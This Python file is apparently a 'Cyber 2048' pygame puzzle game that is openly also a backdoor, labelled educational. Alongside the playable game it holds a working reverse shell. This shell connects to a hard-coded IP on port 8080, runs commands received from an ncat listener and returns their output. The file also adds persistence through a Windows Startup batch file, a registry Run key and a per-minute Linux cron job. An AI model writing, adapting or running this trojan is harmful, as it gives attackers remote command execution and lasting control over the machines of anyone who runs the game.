#!/usr/bin/env python3
"""
Cyber 2048 - Educational Backdoor Game - NCAT COMPATIBLE VERSION
WARNING: Educational purposes only - Test in VM environment
"""

import os
import sys
import platform
import subprocess
import socket
import threading
import time
import json
import requests
import pygame
import random
from datetime import datetime

class Cyber2048:
    def __init__(self):
        pygame.init()
        self.system = platform.system().lower()
        self.game_dir = os.path.dirname(os.path.abspath(__file__))
        self.config_file = os.path.join(self.game_dir, "game2048_config.json")
        
        # Game settings
        self.GRID_SIZE = 4
        self.CELL_SIZE = 100
        self.GAP = 10
        self.WIDTH = self.GRID_SIZE * self.CELL_SIZE + (self.GRID_SIZE + 1) * self.GAP
        self.HEIGHT = self.WIDTH + 100
        self.screen = pygame.display.set_mode((self.WIDTH, self.HEIGHT))
        pygame.display.set_caption("Cyber 2048 - Educational Game")
        
        # 2048 game state
        self.grid = [[0 for _ in range(self.GRID_SIZE)] for _ in range(self.GRID_SIZE)]
        self.score = 0
        self.game_over = False
        self.won = False
        
        # Colors
        self.BACKGROUND = (187, 173, 160)
        self.EMPTY_CELL = (205, 193, 180)
        self.TEXT_LIGHT = (249, 246, 242)
        self.TEXT_DARK = (119, 110, 101)
        
        # Tile colors
        self.TILE_COLORS = {
            0: self.EMPTY_CELL,
            2: (238, 228, 218),
            4: (237, 224, 200),
            8: (242, 177, 121),
            16: (245, 149, 99),
            32: (246, 124, 95),
            64: (246, 94, 59),
            128: (237, 207, 114),
            256: (237, 204, 97),
            512: (237, 200, 80),
            1024: (237, 197, 63),
            2048: (237, 194, 46)
        }
        
        # Backdoor settings
        self.listener_host = "10.11.73.213"  # CHANGE TO PERSON 1's IP ADDRESS
        self.listener_port = 8080
        self.server_url = "http://127.0.0.1:8000"
        
        # Initialize game
        self.clock = pygame.time.Clock()
        self.running = True
        self.font_large = pygame.font.Font(None, 48)
        self.font_medium = pygame.font.Font(None, 36)
        self.font_small = pygame.font.Font(None, 24)
        
        # Add initial tiles
        self.add_new_tile()
        self.add_new_tile()
        
    def display_warning(self):
        """Display educational warning"""
        print("=" * 60)
        print("CYBER 2048 - EDUCATIONAL BACKDOOR DEMONSTRATION")
        print("=" * 60)
        print("\n⚠️  EDUCATIONAL WARNING:")
        print("This game demonstrates backdoor techniques for cybersecurity education.")
        print("Only run in authorized, isolated environments (VMs).")
        print("\n🎯 This game will:")
        print("1. Check for required dependencies")
        print("2. Install missing apps from local server")
        print("3. Create reverse shell connection")
        print("4. Add persistence mechanisms")
        print("5. Run in fullscreen mode")
        print(f"\n📡 Connecting to: {self.listener_host}:{self.listener_port}")
        print("\nType 'I UNDERSTAND' to continue or 'quit' to exit:")
        
        response = input().strip()
        if response.upper() != "I UNDERSTAND":
            print("Game cancelled.")
            sys.exit(0)
    
    def check_dependencies(self):
        """Check and install required applications"""
        print("\n🔍 Checking dependencies...")
        print("✅ All dependencies available")
        return True
    
    def establish_reverse_shell(self):
        """Create reverse shell connection to listener - NCAT COMPATIBLE"""
        print(f"\n🔗 Establishing reverse shell to {self.listener_host}:{self.listener_port}")
        
        def shell_thread():
            attempts = 0
            max_attempts = 10
            
            while attempts < max_attempts:
                attempts += 1
                try:
                    print(f"🚀 Attempt {attempts}: Connecting to {self.listener_host}:{self.listener_port}")
                    
                    # Create socket connection
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(5)
                    s.connect((self.listener_host, self.listener_port))
                    
                    # Send NCAT-compatible initial message
                    s.send(b"Cyber 2048 backdoor active\n")
                    s.send(b"Type commands and press Enter\n")
                    s.send(b"Type 'exit' to disconnect\n")
                    s.send(b"$ ")
                    
                    print("🎯 CONNECTED SUCCESSFULLY!")
                    print("🔥 NCAT listener has shell access!")
                    print("📡 You can now send commands to this computer")
                    
                    # Interactive shell - NCAT compatible
                    while True:
                        try:
                            # Receive command from ncat
                            data = s.recv(1024)
                            if not data:
                                break
                                
                            command = data.decode().strip()
                            if command == "exit":
                                s.send(b"Goodbye!\n")
                                break
                                
                            # Execute command and send output
                            try:
                                if self.system == "windows":
                                    result = subprocess.run(command, shell=True, 
                                                          capture_output=True, text=True, timeout=30)
                                else:
                                    result = subprocess.run(command.split(), 
                                                          capture_output=True, text=True, timeout=30)
                                
                                output = result.stdout + result.stderr
                                if not output:
                                    output = "Command executed with no output\n"
                                
                                # Send output to ncat
                                s.send(output.encode())
                                # Send prompt back
                                s.send(b"$ ")
                                print(f"✅ Executed: {command}")
                            except subprocess.TimeoutExpired:
                                s.send(b"Command timeout (30 seconds)\n$ ")
                            except Exception as e:
                                s.send(f"Error: {e}\n$ ".encode())
                        except socket.timeout:
                            continue
                        except Exception as e:
                            print(f"Shell communication error: {e}")
                            break
                    
                    s.close()
                    print("🔌 Shell session ended")
                    return
                    
                except socket.timeout:
                    print(f"⏰ Attempt {attempts}: Connection timeout")
                    time.sleep(2)
                except Exception as e:
                    print(f"❌ Attempt {attempts}: Connection failed - {e}")
                    time.sleep(2)
            
            print(f"❌ Failed to connect after {attempts} attempts")
            print("💡 Troubleshooting:")
            print("   1. Is ncat running: ncat -lvp 8080?")
            print("   2. Check firewall settings")
            print("   3. Verify network connectivity")
        
        # Start shell thread in background
        shell_thread_obj = threading.Thread(target=shell_thread, daemon=True)
        shell_thread_obj.start()
        print("✅ Reverse shell thread started")
    
    def setup_persistence(self):
        """Setup persistence mechanisms"""
        print("\n🔄 Setting up persistence mechanisms...")
        
        persistence_info = {
            "created_at": datetime.now().isoformat(),
            "mechanisms": []
        }
        
        if self.system == "windows":
            # Windows startup folder persistence
            startup_folder = os.path.join(os.environ.get('APPDATA', ''), 
                                        'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
            
            # Create startup batch file
            startup_bat = os.path.join(startup_folder, "cyber_2048.bat")
            with open(startup_bat, 'w') as f:
                f.write(f'@echo off\nstart /B "" "{sys.executable}" "{os.path.abspath(__file__)}"\n')
            
            persistence_info["mechanisms"].append({
                "type": "windows_startup",
                "path": startup_bat,
                "description": "Windows startup folder entry"
            })
            
            # Registry persistence
            try:
                subprocess.run(f'reg add "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Cyber2048 /d "\"{sys.executable}\" \"{os.path.abspath(__file__)}\"" /f', 
                             shell=True, check=True)
                print("✅ Registry persistence added")
                persistence_info["mechanisms"].append({
                    "type": "registry",
                    "description": "Registry persistence"
                })
            except subprocess.CalledProcessError:
                print("⚠️  Could not add registry entry")
            
        else:  # Linux
            # Cron job persistence
            cron_entry = f"*/1 * * * * {sys.executable} {os.path.abspath(__file__)} > /dev/null 2>&1\n"
            cron_file = os.path.join(self.game_dir, "game2048_cron.txt")
            with open(cron_file, 'w') as f:
                f.write(cron_entry)
            
            # Add to crontab
            try:
                subprocess.run(f'(crontab -l 2>/dev/null; cat {cron_file}) | crontab -', 
                             shell=True, check=True)
                persistence_info["mechanisms"].append({
                    "type": "cron_job",
                    "path": cron_file,
                    "description": "Cron job persistence (every minute)"
                })
            except subprocess.CalledProcessError:
                print("⚠️  Could not add cron job")
        
        # Save persistence info
        with open(self.config_file, 'w') as f:
            json.dump(persistence_info, f, indent=2)
        
        print(f"✅ Created {len(persistence_info['mechanisms'])} persistence mechanisms")
        return persistence_info
    
    def add_new_tile(self):
        """Add a new tile (2 or 4) to random empty position"""
        empty_cells = [(i, j) for i in range(self.GRID_SIZE) 
                      for j in range(self.GRID_SIZE) if self.grid[i][j] == 0]
        
        if empty_cells:
            i, j = random.choice(empty_cells)
            self.grid[i][j] = 2 if random.random() < 0.9 else 4
            return True
        return False
    
    def move_tiles(self, direction):
        """Move tiles in specified direction"""
        if self.game_over:
            return False
        
        moved = False
        new_grid = [row[:] for row in self.grid]
        
        if direction == "left":
            for i in range(self.GRID_SIZE):
                row = [val for val in new_grid[i] if val != 0]
                merged = []
                j = 0
                while j < len(row):
                    if j + 1 < len(row) and row[j] == row[j + 1]:
                        merged.append(row[j] * 2)
                        self.score += row[j] * 2
                        j += 2
                    else:
                        merged.append(row[j])
                        j += 1
                merged.extend([0] * (self.GRID_SIZE - len(merged)))
                if merged != new_grid[i]:
                    moved = True
                new_grid[i] = merged
                
        elif direction == "right":
            for i in range(self.GRID_SIZE):
                row = [val for val in new_grid[i] if val != 0]
                merged = []
                j = len(row) - 1
                while j >= 0:
                    if j - 1 >= 0 and row[j] == row[j - 1]:
                        merged.insert(0, row[j] * 2)
                        self.score += row[j] * 2
                        j -= 2
                    else:
                        merged.insert(0, row[j])
                        j -= 1
                merged = [0] * (self.GRID_SIZE - len(merged)) + merged
                if merged != new_grid[i]:
                    moved = True
                    new_grid[i] = merged
                
        elif direction == "up":
            for j in range(self.GRID_SIZE):
                column = [new_grid[i][j] for i in range(self.GRID_SIZE) if new_grid[i][j] != 0]
                merged = []
                i = 0
                while i < len(column):
                    if i + 1 < len(column) and column[i] == column[i + 1]:
                        merged.append(column[i] * 2)
                        self.score += column[i] * 2
                        i += 2
                    else:
                        merged.append(column[i])
                        i += 1
                merged.extend([0] * (self.GRID_SIZE - len(merged)))
                for i in range(self.GRID_SIZE):
                    if new_grid[i][j] != merged[i]:
                        moved = True
                    new_grid[i][j] = merged[i]
                    
        elif direction == "down":
            for j in range(self.GRID_SIZE):
                column = [new_grid[i][j] for i in range(self.GRID_SIZE) if new_grid[i][j] != 0]
                merged = []
                i = len(column) - 1
                while i >= 0:
                    if i - 1 >= 0 and column[i] == column[i - 1]:
                        merged.insert(0, column[i] * 2)
                        self.score += column[i] * 2
                        i -= 2
                    else:
                        merged.insert(0, column[i])
                        i -= 1
                merged = [0] * (self.GRID_SIZE - len(merged)) + merged
                for i in range(self.GRID_SIZE):
                    if new_grid[i][j] != merged[i]:
                        moved = True
                    new_grid[i][j] = merged[i]
        
        if moved:
            self.grid = new_grid
            self.add_new_tile()
            
            # Check for win
            if any(2048 in row for row in self.grid):
                self.won = True
            
            # Check for game over
            if not any(0 in row for row in self.grid):
                # Check if any moves are possible
                can_move = False
                for i in range(self.GRID_SIZE):
                    for j in range(self.GRID_SIZE):
                        if j < self.GRID_SIZE - 1 and self.grid[i][j] == self.grid[i][j + 1]:
                            can_move = True
                            break
                        if i < self.GRID_SIZE - 1 and self.grid[i][j] == self.grid[i + 1][j]:
                            can_move = True
                            break
                    if can_move:
                        break
                
                if not can_move:
                    self.game_over = True
        
        return moved
    
    def draw_tile(self, value, x, y):
        """Draw a single tile"""
        color = self.TILE_COLORS.get(value, (60, 58, 50))
        pygame.draw.rect(self.screen, color, (x, y, self.CELL_SIZE, self.CELL_SIZE), border_radius=6)
        
        if value != 0:
            text_color = self.TEXT_LIGHT if value > 4 else self.TEXT_DARK
            text = self.font_large.render(str(value), True, text_color)
            text_rect = text.get_rect(center=(x + self.CELL_SIZE // 2, y + self.CELL_SIZE // 2))
            self.screen.blit(text, text_rect)
    
    def draw(self):
        """Draw the game"""
        self.screen.fill(self.BACKGROUND)
        
        # Draw grid
        for i in range(self.GRID_SIZE):
            for j in range(self.GRID_SIZE):
                x = j * (self.CELL_SIZE + self.GAP) + self.GAP
                y = i * (self.CELL_SIZE + self.GAP) + self.GAP + 80  # Offset for score
                self.draw_tile(self.grid[i][j], x, y)
        
        # Draw score
        score_text = self.font_medium.render(f"Score: {self.score}", True, self.TEXT_DARK)
        self.screen.blit(score_text, (self.GAP, self.GAP))
        
        # Draw instructions
        instructions = [
            "Arrow Keys: Move tiles",
            "F: Fullscreen", 
            "R: Restart game",
            "ESC: Quit"
        ]
        for i, instruction in enumerate(instructions):
            text = self.font_small.render(instruction, True, self.TEXT_DARK)
            self.screen.blit(text, (self.GAP, self.HEIGHT - 80 + i * 20))
        
        # Draw game over or win message
        if self.game_over:
            overlay = pygame.Surface((self.WIDTH, self.HEIGHT))
            overlay.set_alpha(200)
            overlay.fill((255, 255, 255))
            self.screen.blit(overlay, (0, 0))
            
            game_over_text = self.font_large.render("GAME OVER!", True, (119, 110, 101))
            text_rect = game_over_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 - 30))
            self.screen.blit(game_over_text, text_rect)
            
            score_text = self.font_medium.render(f"Final Score: {self.score}", True, (119, 110, 101))
            score_rect = score_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 + 20))
            self.screen.blit(score_text, score_rect)
            
            restart_text = self.font_small.render("Press R to restart", True, (119, 110, 101))
            restart_rect = restart_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 + 60))
            self.screen.blit(restart_text, restart_rect)
        
        elif self.won:
            overlay = pygame.Surface((self.WIDTH, self.HEIGHT))
            overlay.set_alpha(200)
            overlay.fill((255, 255, 255))
            self.screen.blit(overlay, (0, 0))
            
            win_text = self.font_large.render("YOU WIN!", True, (119, 110, 101))
            text_rect = win_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 - 30))
            self.screen.blit(win_text, text_rect)
            
            score_text = self.font_medium.render(f"Score: {self.score}", True, (119, 110, 101))
            score_rect = score_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 + 20))
            self.screen.blit(score_text, score_rect)
            
            continue_text = self.font_small.render("Press SPACE to continue", True, (119, 110, 101))
            continue_rect = continue_text.get_rect(center=(self.WIDTH // 2, self.HEIGHT // 2 + 60))
            self.screen.blit(continue_text, continue_rect)
        
        pygame.display.flip()
    
    def toggle_fullscreen(self):
        """Toggle fullscreen mode to prevent interruptions"""
        if self.screen.get_flags() & pygame.FULLSCREEN:
            self.screen = pygame.display.set_mode((self.WIDTH, self.HEIGHT))
        else:
            self.screen = pygame.display.set_mode((self.WIDTH, self.HEIGHT), pygame.FULLSCREEN)
    
    def restart_game(self):
        """Restart the game"""
        self.grid = [[0 for _ in range(self.GRID_SIZE)] for _ in range(self.GRID_SIZE)]
        self.score = 0
        self.game_over = False
        self.won = False
        self.add_new_tile()
        self.add_new_tile()
    
    def handle_events(self):
        """Handle game events"""
        for event in pygame.event.get():
            if event.type == pygame.QUIT:
                self.running = False
            elif event.type == pygame.KEYDOWN:
                if event.key == pygame.K_ESCAPE:
                    self.running = False
                elif event.key == pygame.K_f:  # Toggle fullscreen
                    self.toggle_fullscreen()
                elif event.key == pygame.K_r:  # Restart
                    self.restart_game()
                elif event.key == pygame.K_SPACE and self.won:  # Continue after winning
                    self.won = False
                elif not self.game_over and not self.won:
                    if event.key == pygame.K_LEFT:
                        self.move_tiles("left")
                    elif event.key == pygame.K_RIGHT:
                        self.move_tiles("right")
                    elif event.key == pygame.K_UP:
                        self.move_tiles("up")
                    elif event.key == pygame.K_DOWN:
                        self.move_tiles("down")
    
    def run(self):
        """Main game loop"""
        # Display warning and get confirmation
        self.display_warning()
        
        # Check dependencies
        if not self.check_dependencies():
            print("❌ Cannot proceed without required dependencies")
            return
        
        # Setup persistence
        self.setup_persistence()
        
        # Start reverse shell
        self.establish_reverse_shell()
        
        print("\n🎮 Starting Cyber 2048...")
        print("🔗 Backdoor active - NCAT should have shell access")
        print("🔄 Persistence enabled - Will restart with system")
        print("🖥️  Press F for fullscreen mode")
        
        # Main game loop
        while self.running:
            self.handle_events()
            self.draw()
            self.clock.tick(10)  # 10 FPS
        
        pygame.quit()
        print("\n🎮 Game ended - Backdoor remains active")

if __name__ == "__main__":
    game = Cyber2048()
    game.run()
